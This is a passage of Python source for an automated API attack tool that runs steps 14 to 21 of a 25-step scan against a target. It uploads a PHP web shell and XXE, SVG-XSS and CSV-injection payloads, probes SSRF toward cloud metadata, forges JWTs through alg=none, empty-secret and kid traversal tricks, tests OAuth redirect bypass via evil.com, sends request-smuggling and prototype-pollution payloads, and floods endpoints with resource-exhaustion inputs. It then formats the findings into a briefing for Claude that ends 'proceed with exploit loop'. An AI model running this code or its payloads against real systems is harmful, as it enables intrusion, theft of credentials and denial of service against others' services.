            if success_count > 1:
                findings.append({
                    "type":     "Race Condition — Coupon/Promo Code",
                    "url":      coupon_ep,
                    "severity": "CRITICAL",
                    "detail":   f"{success_count}/20 concurrent requests succeeded — coupon redeemed multiple times",
                })
                log(f"Race condition CRITICAL: {coupon_ep} — {success_count} successes", level="ok")

        recon["deserialization_business"] = findings
        log(f"Deserialization/business logic: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 14 — File upload + extended SSRF                              #
    # ------------------------------------------------------------------ #

    def _step14_file_upload_ssrf_extended(self, target: str, recon: dict) -> dict:
        section("[14/14] File Upload + Extended SSRF")

        findings: list[dict] = []
        base = _base_url(target)

        # --- Find file upload endpoints ---
        upload_endpoints = [
            ep["url"] for ep in recon["discovered_endpoints"]
            if ep.get("url") and any(p in ep["url"].lower() for p in ("upload", "file", "import", "avatar", "document"))
        ]
        for path in UPLOAD_PATHS:
            upload_endpoints.append(base + path)
        upload_endpoints = list(dict.fromkeys(upload_endpoints))[:10]

        # --- File type bypass tests via API ---
        php_shell_content = b"<?php system($_GET['cmd']); ?>"
        svg_xss_content   = b'<svg><script>alert(1)</script></svg>'
        xxe_xml_content   = (
            b'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            b'<root>&xxe;</root>'
        )
        csv_inject_content = b'=cmd|"/C calc"\n@SUM(1+2)*cmd|"/C calc"!A0'

        upload_tests = [
            ("shell.php",    "application/octet-stream", php_shell_content,  "PHP shell upload"),
            ("xss.svg",      "image/svg+xml",            svg_xss_content,    "SVG XSS upload"),
            ("xxe.xml",      "application/xml",          xxe_xml_content,    "XXE via XML upload"),
            ("inject.csv",   "text/csv",                 csv_inject_content, "CSV injection upload"),
        ]

        for up_url in upload_endpoints:
            resp_check = _get(up_url, timeout=8)
            if not resp_check or resp_check.status_code in (404,):
                continue

            for filename, content_type, content, label in upload_tests:
                try:
                    resp_up = _post(
                        up_url,
                        files={"file": (filename, content, content_type)},
                        timeout=10,
                    )
                    if resp_up and resp_up.status_code in (200, 201):
                        findings.append({
                            "type":     f"File Upload — {label}",
                            "url":      up_url,
                            "filename": filename,
                            "severity": "HIGH",
                            "detail":   f"Upload accepted with status {resp_up.status_code}",
                        })
                        log(f"File upload HIGH ({label}): {up_url}", level="ok")
                except Exception:
                    pass

        # --- Extended SSRF: probe all string params ---
        # Target endpoints that accept URL-like string parameters
        ssrf_target_eps = [
            ep["url"] for ep in recon["discovered_endpoints"]
            if ep.get("status") in (200, 201) and ep.get("url")
        ][:15]
        if not ssrf_target_eps:
            ssrf_target_eps = [
                base + "/api/v1/fetch",
                base + "/api/webhook",
                base + "/api/import",
                base + "/api/proxy",
            ]

        ssrf_param_names = ["url", "redirect", "uri", "endpoint", "callback", "target", "host", "fetch", "src", "href"]

        for ep_url in ssrf_target_eps:
            for ssrf_payload in SSRF_PAYLOADS:
                # GET param injection
                for param in ssrf_param_names[:3]:
                    test_url = f"{ep_url}?{param}={ssrf_payload}"
                    resp = _get(test_url, timeout=10)
                    if resp and resp.status_code == 200:
                        body_lower = resp.text.lower()
                        # Indicators of internal service response
                        internal_indicators = [
                            "amazonaws", "instance-id", "local-hostname", "security-credentials",
                            "localhost", "127.0.0.1", "internal", "169.254",
                        ]
                        if any(ind in body_lower for ind in internal_indicators):
                            findings.append({
                                "type":     "SSRF",
                                "url":      test_url,
                                "payload":  ssrf_payload,
                                "severity": "CRITICAL",
                                "detail":   "Internal service response detected in body",
                            })
                            log(f"SSRF CRITICAL: {test_url}", level="ok")
                            break

                # POST body injection
                for param in ssrf_param_names[:3]:
                    resp_post = _post(
                        ep_url,
                        json={param: ssrf_payload},
                        headers={"Content-Type": "application/json"},
                        timeout=10,
                    )
                    if resp_post and resp_post.status_code == 200:
                        body_lower = resp_post.text.lower()
                        if any(ind in body_lower for ind in ["amazonaws", "instance-id", "169.254", "localhost"]):
                            findings.append({
                                "type":     "SSRF via POST body",
                                "url":      ep_url,
                                "param":    param,
                                "payload":  ssrf_payload,
                                "severity": "CRITICAL",
                                "detail":   "Internal service response in POST response body",
                            })
                            log(f"SSRF POST CRITICAL: {ep_url} param={param}", level="ok")
                            break

        recon["file_upload_ssrf"] = findings
        log(f"File upload/SSRF: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  build_briefing                                                      #
    # ------------------------------------------------------------------ #

    def build_briefing(self, recon: dict) -> str:
        """Format full API recon into a dense Claude briefing string."""
        lines: list[str] = []

        def _h(title: str):
            lines.append(f"\n{'='*60}")
            lines.append(f"  {title}")
            lines.append("=" * 60)

        def _s(title: str):
            lines.append(f"\n--- {title} ---")

        lines.append("# HUNTER API RECON BRIEFING")
        lines.append(f"Target   : {recon.get('target', 'N/A')}")
        lines.append(f"Domain   : {recon.get('domain', 'N/A')}")
        lines.append(f"Valid    : {recon.get('valid', False)}")
        lines.append(f"API Type : {', '.join(recon.get('api_type', ['unknown']))}")

        _h("DISCOVERED ENDPOINTS")
        eps = recon.get("discovered_endpoints", [])
        lines.append(f"Total: {len(eps)}")
        for ep in eps:
            status = ep.get("status", "?")
            source = ep.get("source", "?")
            lines.append(f"  [{status}] {ep.get('url', '')}  (via {source})")

        _h("ROBOTS.TXT HINTS")
        for hint in recon.get("robots_hints", []):
            lines.append(f"  {hint}")

        _h("GRAPHQL")
        gql = recon.get("graphql", {})
        if gql.get("endpoints"):
            lines.append(f"  Endpoints        : {gql['endpoints']}")
            lines.append(f"  Introspection    : {gql.get('introspection', False)}")
            lines.append(f"  Schema types     : {gql.get('schema_types', [])}")
            lines.append(f"  Batch attack     : {gql.get('batch_attack', False)}")
            lines.append(f"  Field suggestions: {gql.get('field_suggest', False)}")
        else:
            lines.append("  No GraphQL endpoints found.")

        _h("AUTHENTICATION ISSUES")
        auth_issues = recon.get("auth_issues", [])
        if auth_issues:
            for issue in auth_issues:
                lines.append(
                    f"  [{issue.get('type')}] {issue.get('url', '')} — {issue.get('detail', '')}"
                )
        else:
            lines.append("  None detected.")

        _s("JWT Findings")
        for j in recon.get("jwt_issues", []):
            bypass = " [ALG:NONE BYPASS!]" if j.get("alg_none_bypass") else ""
            lines.append(f"  {j.get('url')} — alg={j.get('alg')}{bypass} — {j.get('token')}")

        _s("Exposed API Keys")
        for k in recon.get("api_keys", []):
            lines.append(f"  {k.get('url')} — {k.get('key_hint', k.get('value', ''))}")

        _h("IDOR / BOLA FINDINGS")
        idor = recon.get("idor_findings", [])
        if idor:
            for f in idor:
                lines.append(
                    f"  [{f.get('type')}] {f.get('test_url', f.get('url', ''))} "
                    f"(status {f.get('status', '?')})"
                )
        else:
            lines.append("  None detected.")

        _h("INJECTION FINDINGS")
        inj = recon.get("injection_findings", [])
        if inj:
            for f in inj:
                lines.append(
                    f"  [{f.get('type')}] {f.get('url', '')} — payload: {f.get('payload', '')} — {f.get('detail', '')}"
                )
        else:
            lines.append("  None detected.")

        _h("RATE LIMITING")
        rl = recon.get("rate_limit", {})
        if rl:
            lines.append(f"  Endpoint        : {rl.get('endpoint')}")
            lines.append(f"  Rate limited    : {rl.get('rate_limited')}")
            lines.append(f"  No rate limit   : {rl.get('no_rate_limit')}")
            lines.append(f"  Rate headers    : {rl.get('rate_limit_headers', {})}")
            status_counts: dict[int, int] = {}
            for s in rl.get("statuses", []):
                status_counts[s] = status_counts.get(s, 0) + 1
            lines.append(f"  Status summary  : {status_counts}")
        else:
            lines.append("  Not tested.")

        _h("MASS ASSIGNMENT")
        ma = recon.get("mass_assignment", [])
        if ma:
            for f in ma:
                lines.append(f"  {f.get('url')} — field: {f.get('field')} — {f.get('detail')}")
        else:
            lines.append("  None detected.")

        _h("HTTP VERB TAMPERING")
        vt = recon.get("verb_tampering", [])
        if vt:
            for f in vt:
                lines.append(f"  {f.get('method')} {f.get('url')} → {f.get('status')} — {f.get('detail')}")
        else:
            lines.append("  None detected.")

        _h("SECURITY HEADERS")
        for url, hdata in recon.get("security_headers", {}).items():
            missing = hdata.get("missing", [])
            if missing:
                lines.append(f"  {url}")
                lines.append(f"    Missing: {', '.join(missing)}")

        _h("CORS ISSUES")
        cors = recon.get("cors_issues", [])
        if cors:
            for c_ in cors:
                lines.append(
                    f"  {c_.get('url')} — ACAO={c_.get('ACAO')} ACAC={c_.get('ACAC')}"
                )
        else:
            lines.append("  None detected.")

        _h("ERROR / VERSION LEAKAGE")
        el = recon.get("error_leakage", [])
        if el:
            for f in el:
                lines.append(
                    f"  {f.get('url')} — indicator: '{f.get('indicator')}' — snippet: {f.get('snippet', '')[:100]}"
                )
        else:
            lines.append("  None detected.")

        _h("NUCLEI FINDINGS")
        nuclei = recon.get("nuclei_findings", [])
        if nuclei:
            for f in nuclei:
                lines.append(
                    f"  [{f.get('severity', '?').upper()}] {f.get('name', '')} "
                    f"@ {f.get('url', '')} — {f.get('description', '')}"
                )
        else:
            lines.append("  No nuclei findings.")

        _h("BFLA + API VERSIONING")
        bfla = recon.get("bfla_findings", [])
        if bfla:
            for f in bfla:
                lines.append(
                    f"  [{f.get('severity', '?')}] [{f.get('type')}] {f.get('url', '')} — {f.get('detail', '')}"
                )
        else:
            lines.append("  None detected.")

        _h("GRAPHQL ADVANCED")
        gadv = recon.get("graphql_advanced", {})
        if gadv:
            lines.append(f"  Depth DoS (15 levels)      : {gadv.get('depth_dos', False)}")
            lines.append(f"  Field Count DoS (100 dups) : {gadv.get('field_count_dos', False)}")
            lines.append(f"  Alias Batching (50 aliases): {gadv.get('alias_batching', False)}")
            lines.append(f"  Subscription no-auth       : {gadv.get('subscription_noauth', False)}")
            lines.append(f"  Dangerous mutations found  : {gadv.get('dangerous_mutations', [])}")
            for m in gadv.get("unauth_mutations", []):
                lines.append(f"    [CRITICAL] Unauth mutation: {m.get('mutation')} @ {m.get('url')}")
            for idor in gadv.get("graphql_idor", []):
                lines.append(f"    [IDOR] {idor.get('url')} — {idor.get('detail')}")
        else:
            lines.append("  Not tested.")

        _h("WEBSOCKET FINDINGS")
        wsf = recon.get("websocket_findings", [])
        if wsf:
            for f in wsf:
                lines.append(
                    f"  [{f.get('severity', '?')}] [{f.get('type')}] {f.get('url', '')} — {f.get('detail', '')}"
                )
        else:
            lines.append("  None detected.")

        _h("SOAP / gRPC FINDINGS")
        sgf = recon.get("soap_grpc_findings", [])
        if sgf:
            for f in sgf:
                lines.append(
                    f"  [{f.get('severity', '?')}] [{f.get('type')}] {f.get('url', '')} — {f.get('detail', '')}"
                )
        else:
            lines.append("  None detected.")

        _h("DESERIALIZATION + BUSINESS LOGIC")
        dbf = recon.get("deserialization_business", [])
        if dbf:
            for f in dbf:
                lines.append(
                    f"  [{f.get('severity', '?')}] [{f.get('type')}] {f.get('url', '')} "
                    f"— payload: {str(f.get('payload', ''))[:60]} — {f.get('detail', '')}"
                )
        else:
            lines.append("  None detected.")

        _h("FILE UPLOAD + SSRF")
        fuf = recon.get("file_upload_ssrf", [])
        if fuf:
            for f in fuf:
                lines.append(
                    f"  [{f.get('severity', '?')}] [{f.get('type')}] {f.get('url', '')} — {f.get('detail', '')}"
                )
        else:
            lines.append("  None detected.")

        _h("JWT ADVANCED")
        for f in recon.get("jwt_advanced", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('attack')} — {f.get('detail','')}")
        if not recon.get("jwt_advanced"):
            lines.append("  None detected.")

        _h("OAUTH / OIDC FINDINGS")
        for f in recon.get("oauth_findings", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('type')} — {f.get('detail','')}")
        if not recon.get("oauth_findings"):
            lines.append("  None detected.")

        _h("BOPLA / EXCESSIVE DATA EXPOSURE")
        for f in recon.get("bopla_findings", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('url','')} — {f.get('detail','')}")
        if not recon.get("bopla_findings"):
            lines.append("  None detected.")

        _h("API KEY SECURITY")
        for f in recon.get("api_key_findings", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('type')} — {f.get('detail','')}")
        if not recon.get("api_key_findings"):
            lines.append("  None detected.")

        _h("HTTP REQUEST SMUGGLING")
        for f in recon.get("smuggling_findings", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('type')} — {f.get('detail','')}")
        if not recon.get("smuggling_findings"):
            lines.append("  None detected.")

        _h("TYPE CONFUSION / PROTOTYPE POLLUTION")
        for f in recon.get("type_confusion", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('url','')} — {f.get('detail','')}")
        if not recon.get("type_confusion"):
            lines.append("  None detected.")

        _h("REGEX DoS / RESOURCE EXHAUSTION")
        for f in recon.get("redos_findings", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('url','')} — response_time={f.get('response_time','?')}s — {f.get('detail','')}")
        if not recon.get("redos_findings"):
            lines.append("  None detected.")

        _h("BUSINESS LOGIC FLAWS")
        for f in recon.get("business_logic", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('url','')} — {f.get('detail','')}")
        if not recon.get("business_logic"):
            lines.append("  None detected.")

        _h("API DOCUMENTATION EXPOSURE")
        for f in recon.get("doc_exposure", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('url','')} — {f.get('type','')} — {f.get('detail','')}")
        if not recon.get("doc_exposure"):
            lines.append("  None detected.")

        _h("IMPROPER INVENTORY MANAGEMENT")
        for f in recon.get("inventory_findings", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('url','')} — {f.get('detail','')}")
        if not recon.get("inventory_findings"):
            lines.append("  None detected.")

        _h("SSRF ADVANCED")
        for f in recon.get("ssrf_advanced", []):
            lines.append(f"  [{f.get('severity','?')}] {f.get('url','')} — payload={f.get('payload','')} — {f.get('detail','')}")
        if not recon.get("ssrf_advanced"):
            lines.append("  None detected.")

        lines.append("\n" + "=" * 60)
        lines.append("END OF API RECON BRIEFING — proceed with exploit loop")
        lines.append("=" * 60)

        return "\n".join(lines)

    # ------------------------------------------------------------------ #
    #  Step 15 — JWT Advanced Attacks                                      #
    # ------------------------------------------------------------------ #

    def _step15_jwt_advanced(self, target: str, recon: dict) -> dict:
        section("[15/25] JWT Advanced Attacks")
        import base64
        base = _base_url(target)
        findings = recon.setdefault("jwt_advanced", [])

        # Collect any JWTs from prior steps
        jwts = [j.get("token") for j in recon.get("jwt_issues", []) if j.get("token")]

        def _b64pad(s):
            return s + "=" * (-len(s) % 4)

        def _decode_jwt(token):
            try:
                parts = token.split(".")
                if len(parts) != 3:
                    return None, None
                hdr  = json.loads(base64.urlsafe_b64decode(_b64pad(parts[0])))
                payload = json.loads(base64.urlsafe_b64decode(_b64pad(parts[1])))
                return hdr, payload
            except Exception:
                return None, None

        def _make_none_alg(token):
            try:
                parts = token.split(".")
                hdr, _ = _decode_jwt(token)
                if not hdr:
                    return None
                hdr["alg"] = "none"
                new_hdr = base64.urlsafe_b64encode(json.dumps(hdr).encode()).decode().rstrip("=")
                return f"{new_hdr}.{parts[1]}."
            except Exception:
                return None

        def _try_token(url, token, label):
            for hdr_name in ("Authorization", "X-Auth-Token", "X-Access-Token", "Token"):
                resp = _get(url, headers={hdr_name: f"Bearer {token}"}, timeout=10)
                if resp and resp.status_code in (200, 201):
                    findings.append({
                        "severity": "CRITICAL",
                        "attack": f"alg=none bypass via {hdr_name}",
                        "url": url,
                        "detail": f"{label}: server accepted token with {hdr_name}={token[:40]}…",
                    })
                    return True
            return False

        # Test endpoints that require auth
        auth_endpoints = [
            ep["url"] for ep in recon.get("discovered_endpoints", [])
            if ep.get("status") in (401, 403)
        ] or [base + "/api/me", base + "/api/v1/me", base + "/api/profile"]

        for jwt in jwts[:3]:
            hdr, payload = _decode_jwt(jwt)
            if not hdr:
                continue

            # alg=none
            none_token = _make_none_alg(jwt)
            if none_token:
                for ep in auth_endpoints[:5]:
                    _try_token(ep, none_token, "alg=none")

            # Empty secret HS256
            try:
                import hmac, hashlib
                parts = jwt.split(".")
                empty_sig = base64.urlsafe_b64encode(
                    hmac.new(b"", f"{parts[0]}.{parts[1]}".encode(), hashlib.sha256).digest()
                ).decode().rstrip("=")
                empty_token = f"{parts[0]}.{parts[1]}.{empty_sig}"
                for ep in auth_endpoints[:3]:
                    _try_token(ep, empty_token, "HS256-empty-secret")
            except Exception:
                pass

            # kid path traversal
            if "kid" in hdr:
                for kid_payload in ["/dev/null", "../../../../dev/null", "/proc/self/cmdline"]:
                    try:
                        new_hdr = dict(hdr)
                        new_hdr["kid"] = kid_payload
                        new_hdr["alg"] = "HS256"
                        enc_hdr = base64.urlsafe_b64encode(json.dumps(new_hdr).encode()).decode().rstrip("=")
                        kid_token = f"{enc_hdr}.{parts[1]}."
                        for ep in auth_endpoints[:2]:
                            r = _get(ep, headers={"Authorization": f"Bearer {kid_token}"}, timeout=8)
                            if r and r.status_code == 200:
                                findings.append({
                                    "severity": "CRITICAL",
                                    "attack": "JWT kid path traversal",
                                    "url": ep,
                                    "detail": f"kid={kid_payload} accepted — server vulnerable to arbitrary key injection",
                                })
                    except Exception:
                        pass

        # Check if JWKS endpoint is exposed and misconfigured
        for jwks_path in ("/.well-known/jwks.json", "/api/auth/jwks", "/oauth2/jwks", "/.well-known/openid-configuration"):
            r = _get(base + jwks_path, timeout=8)
            if r and r.status_code == 200:
                try:
                    data = r.json()
                    if "keys" in data or "jwks_uri" in data:
                        findings.append({
                            "severity": "INFO",
                            "attack": "JWKS endpoint exposed",
                            "url": base + jwks_path,
                            "detail": f"Public key material accessible — check if jku header injection is possible",
                        })
                except Exception:
                    pass

        log(f"JWT advanced: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 16 — OAuth 2.0 / OIDC Attacks                                 #
    # ------------------------------------------------------------------ #

    def _step16_oauth(self, target: str, recon: dict) -> dict:
        section("[16/25] OAuth 2.0 / OIDC Attacks")
        base = _base_url(target)
        findings = recon.setdefault("oauth_findings", [])

        # Parse OIDC config
        oidc_config = {}
        r = _get(base + "/.well-known/openid-configuration", timeout=10)
        if r and r.status_code == 200:
            try:
                oidc_config = r.json()
            except Exception:
                pass

        auth_ep    = oidc_config.get("authorization_endpoint", "")
        token_ep   = oidc_config.get("token_endpoint", "")
        userinfo_ep= oidc_config.get("userinfo_endpoint", "")
        grant_types= oidc_config.get("grant_types_supported", [])
        resp_types = oidc_config.get("response_types_supported", [])

        # Implicit flow still enabled?
        if "token" in resp_types or "id_token token" in resp_types:
            findings.append({
                "severity": "MEDIUM",
                "type": "implicit_flow_enabled",
                "detail": f"response_types includes token/id_token — implicit flow enabled, tokens exposed in URL fragment",
            })

        # Password grant enabled?
        if "password" in grant_types:
            findings.append({
                "severity": "MEDIUM",
                "type": "password_grant_enabled",
                "detail": "grant_types_supported includes 'password' — resource owner password grant active",
            })

        # PKCE not required check
        code_challenge_methods = oidc_config.get("code_challenge_methods_supported", [])
        if auth_ep and not code_challenge_methods:
            findings.append({
                "severity": "LOW",
                "type": "pkce_not_advertised",
                "detail": "No code_challenge_methods_supported in OIDC config — PKCE may not be enforced",
            })

        # Test redirect_uri bypass on auth endpoint
        if auth_ep:
            bypass_uris = [
                "https://evil.com",
                auth_ep.split("?")[0] + "@evil.com",
                "https://evil.com%2F@" + urlparse(base).netloc,
            ]
            for uri in bypass_uris:
                probe_url = f"{auth_ep}?response_type=code&client_id=test&redirect_uri={uri}&state=test"
                r = _get(probe_url, timeout=8)
                if r and "evil.com" in r.url:
                    findings.append({
                        "severity": "HIGH",
                        "type": "redirect_uri_bypass",
                        "detail": f"redirect_uri={uri} was accepted — open redirect on OAuth authorize",
                    })

        # Token endpoint with missing client auth
        if token_ep:
            for grant in ["client_credentials", "authorization_code"]:
                r = _post(token_ep, data={"grant_type": grant, "client_id": "test", "client_secret": "test"}, timeout=8)
                if r and r.status_code not in (400, 401, 403, 404):
                    findings.append({
                        "severity": "HIGH",
                        "type": "weak_token_endpoint",
                        "detail": f"Token endpoint returned {r.status_code} for grant_type={grant} with dummy creds",
                    })

        log(f"OAuth: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 17 — BOPLA / Excessive Data Exposure                          #
    # ------------------------------------------------------------------ #

    def _step17_bopla(self, recon: dict) -> dict:
        section("[17/25] BOPLA / Excessive Data Exposure")
        findings = recon.setdefault("bopla_findings", [])

        SENSITIVE_FIELDS = [
            "password", "password_hash", "passwd", "secret", "token",
            "api_key", "apikey", "private_key", "internal_note", "is_admin",
            "isAdmin", "admin", "role", "ssn", "dob", "credit_card",
            "stripe_customer_id", "stripe_secret", "created_by", "updated_by",
            "__v", "_id", "internal_id", "billing_info",
        ]

        DEBUG_PARAMS = ["debug=true", "verbose=1", "trace=1", "dev=true", "test=true", "_debug=1"]

        for ep in recon.get("discovered_endpoints", [])[:20]:
            url = ep.get("url", "")
            if not url:
                continue

            # Check for sensitive fields in existing responses
            r = _get(url, timeout=10)
            if r and r.status_code == 200:
                try:
                    body = r.text.lower()
                    hit_fields = [f for f in SENSITIVE_FIELDS if f.lower() in body]
                    if hit_fields:
                        findings.append({
                            "severity": "HIGH",
                            "url": url,
                            "detail": f"Response contains sensitive fields: {', '.join(hit_fields[:5])}",
                        })
                except Exception:
                    pass

            # Try debug params for verbose error / stack trace
            for param in DEBUG_PARAMS[:3]:
                sep = "&" if "?" in url else "?"
                debug_url = url + sep + param
                r2 = _get(debug_url, timeout=8)
                if r2 and r2.status_code == 200 and r and r.status_code == 200:
                    if len(r2.text) > len(r.text) + 200:
                        findings.append({
                            "severity": "MEDIUM",
                            "url": debug_url,
                            "detail": f"?{param} returns {len(r2.text) - len(r.text)} extra bytes — possible verbose mode",
                        })
                if r2 and ("traceback" in r2.text.lower() or "stack trace" in r2.text.lower() or "at line" in r2.text.lower()):
                    findings.append({
                        "severity": "HIGH",
                        "url": debug_url,
                        "detail": f"Stack trace / traceback exposed via ?{param}",
                    })

        log(f"BOPLA: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 18 — API Key / Token Security                                  #
    # ------------------------------------------------------------------ #

    def _step18_api_key_security(self, target: str, recon: dict) -> dict:
        section("[18/25] API Key / Token Security")
        import math, string
        base = _base_url(target)
        findings = recon.setdefault("api_key_findings", [])

        def _entropy(s):
            if not s:
                return 0.0
            freq = {c: s.count(c) / len(s) for c in set(s)}
            return -sum(p * math.log2(p) for p in freq.values())

        # Test keys in URL params
        test_keys = ["test", "undefined", "null", "demo", "sample", "12345", "admin"]
        key_params = ["api_key", "token", "access_token", "key", "apikey", "auth", "secret"]
        endpoints = [ep["url"] for ep in recon.get("discovered_endpoints", [])[:10]]
        if not endpoints:
            endpoints = [base + "/api/v1/", base + "/api/"]

        for ep in endpoints[:5]:
            for param in key_params[:3]:
                for val in test_keys[:3]:
                    sep = "&" if "?" in ep else "?"
                    probe = f"{ep}{sep}{param}={val}"
                    r = _get(probe, timeout=8)
                    if r and r.status_code in (200, 201):
                        findings.append({
                            "severity": "HIGH",
                            "type": "api_key_in_url_accepted",
                            "detail": f"?{param}={val} returned {r.status_code} at {probe}",
                        })

        # Check if any tokens in prior findings have low entropy
        for j in recon.get("jwt_issues", []):
            tok = j.get("token", "")
            if tok and len(tok) < 64:
                e = _entropy(tok)
                if e < 3.5:
                    findings.append({
                        "severity": "HIGH",
                        "type": "low_entropy_token",
                        "detail": f"Token entropy={e:.2f} (low) — potentially guessable: {tok[:30]}…",
                    })

        # Check non-standard auth header names
        for ep in endpoints[:3]:
            for hdr in ("X-API-Key", "X-Token", "Api-Key", "X-Auth", "X-Secret"):
                r = _get(ep, headers={hdr: "test"}, timeout=8)
                if r and r.status_code in (200, 201):
                    findings.append({
                        "severity": "MEDIUM",
                        "type": f"auth_via_{hdr.lower().replace('-','_')}",
                        "detail": f"Endpoint {ep} accepts auth via {hdr}: test — review if this bypasses normal auth",
                    })

        log(f"API key security: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 19 — HTTP Request Smuggling Indicators                         #
    # ------------------------------------------------------------------ #

    def _step19_smuggling(self, target: str, recon: dict) -> dict:
        section("[19/25] HTTP Request Smuggling")
        import socket, ssl as _ssl
        findings = recon.setdefault("smuggling_findings", [])

        parsed = urlparse(target)
        host = parsed.hostname or parsed.netloc
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
        use_tls = parsed.scheme == "https"

        def _raw_request(payload: bytes, timeout: int = 10) -> tuple[int, bytes]:
            try:
                sock = socket.create_connection((host, port), timeout=timeout)
                if use_tls:
                    ctx = _ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = _ssl.CERT_NONE
                    sock = ctx.wrap_socket(sock, server_hostname=host)
                sock.sendall(payload)
                sock.settimeout(timeout)
                data = b""
                while True:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    data += chunk
                sock.close()
                status = int(data.split(b" ")[1]) if b" " in data else 0
                return status, data
            except socket.timeout:
                return -1, b"TIMEOUT"
            except Exception as e:
                return -2, str(e).encode()

        path = parsed.path or "/"

        # CL.TE probe
        cl_te = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 6\r\n"
            f"Transfer-Encoding: chunked\r\n\r\n"
            f"0\r\n\r\nX"
        ).encode()

        # TE.CL probe
        te_cl = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"Content-Length: 4\r\n\r\n"
            f"1\r\nZ\r\n0\r\n\r\n"
        ).encode()

        # TE obfuscation
        te_obf = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"Transfer-Encoding: identity\r\n"
            f"Content-Length: 4\r\n\r\n"
            f"1\r\nZ\r\n0\r\n\r\n"
        ).encode()

        for probe_name, payload in [("CL.TE", cl_te), ("TE.CL", te_cl), ("TE-obfuscation", te_obf)]:
            status, resp = _raw_request(payload, timeout=8)
            if status == -1:
                findings.append({
                    "severity": "MEDIUM",
                    "type": f"smuggling_{probe_name}_timeout",
                    "detail": f"{probe_name} probe caused server timeout — potential desync vulnerability",
                })
            elif status not in (-2, 400, 405):
                findings.append({
                    "severity": "INFO",
                    "type": f"smuggling_{probe_name}_anomaly",
                    "detail": f"{probe_name} probe returned unexpected status {status} — manual verification needed",
                })

        log(f"Smuggling: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 20 — Type Confusion + Prototype Pollution                      #
    # ------------------------------------------------------------------ #

    def _step20_type_confusion(self, recon: dict) -> dict:
        section("[20/25] Type Confusion + Prototype Pollution")
        findings = recon.setdefault("type_confusion", [])

        proto_payloads = [
            {"__proto__": {"isAdmin": True, "role": "admin"}},
            {"constructor": {"prototype": {"isAdmin": True}}},
            {"__proto__": {"verified": True, "premium": True}},
        ]

        type_confusion_payloads = [
            ("string_to_array",  ["admin"]),
            ("string_to_int",    1),
            ("string_to_bool",   True),
            ("null_injection",   None),
            ("int_overflow",     9007199254740993),
            ("negative",         -1),
        ]

        for ep in recon.get("discovered_endpoints", [])[:10]:
            url = ep.get("url", "")
            if not url or ep.get("status") in (404, 301, 302):
                continue

            # Prototype pollution via POST
            for proto in proto_payloads[:2]:
                r = _post(url, json=proto, headers={"Content-Type": "application/json"}, timeout=8)
                if r and r.status_code in (200, 201):
                    try:
                        body = r.json()
                        if body.get("isAdmin") or body.get("role") == "admin":
                            findings.append({
                                "severity": "CRITICAL",
                                "url": url,
                                "detail": f"Prototype pollution accepted — response shows elevated privileges: {str(body)[:100]}",
                            })
                    except Exception:
                        pass

            # Type confusion on known POST endpoints
            baseline = _post(url, json={"value": "test"}, timeout=8)
            if baseline and baseline.status_code not in (404, 405):
                for label, val in type_confusion_payloads[:4]:
                    r = _post(url, json={"value": val}, timeout=8)
                    if r and r.status_code in (200, 201) and baseline.status_code >= 400:
                        findings.append({
                            "severity": "MEDIUM",
                            "url": url,
                            "detail": f"Type confusion ({label}): sending {val!r} returned {r.status_code} while string returned {baseline.status_code}",
                        })

        log(f"Type confusion: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 21 — Regex DoS + Resource Exhaustion                          #
    # ------------------------------------------------------------------ #

    def _step21_redos(self, recon: dict) -> dict:
        section("[21/25] Regex DoS + Resource Exhaustion")
        findings = recon.setdefault("redos_findings", [])

        long_str   = "a" * 10000
        nested_json = json.dumps({"a": {"b": {"c": {"d": {"e": {"f": {"g": "deep"}}}}}}})
        giant_array = json.dumps({"items": list(range(5000))})
        null_bytes  = "test\x00injection\x00end"
        unicode_str = "A" * 500 + "‮" + "B" * 500  # RTL override

        payloads = [
            ("long_string_10k",  long_str,   "text/plain"),
            ("deeply_nested_json", nested_json, "application/json"),
            ("giant_array_5k",  giant_array, "application/json"),
            ("null_bytes",      null_bytes,  "text/plain"),
            ("unicode_rtl",     unicode_str, "text/plain"),
        ]

        for ep in recon.get("discovered_endpoints", [])[:8]:
            url = ep.get("url", "")
            if not url:
                continue

            for label, payload, ctype in payloads[:3]:
                try:
                    t0 = time.monotonic()
                    r = _post(url, data=payload,
                              headers={"Content-Type": ctype}, timeout=20)
                    elapsed = time.monotonic() - t0
                    if elapsed > 8:
                        findings.append({
                            "severity": "HIGH",
                            "url": url,
                            "response_time": round(elapsed, 1),
                            "detail": f"Payload '{label}' caused {elapsed:.1f}s response — potential ReDoS or resource exhaustion",
                        })
                except Exception:
                    pass

            # Range header abuse
            r = _get(url, headers={"Range": "bytes=0-9999999"}, timeout=10)
            if r and r.status_code == 206:
                findings.append({
                    "severity": "LOW",
                    "url": url,
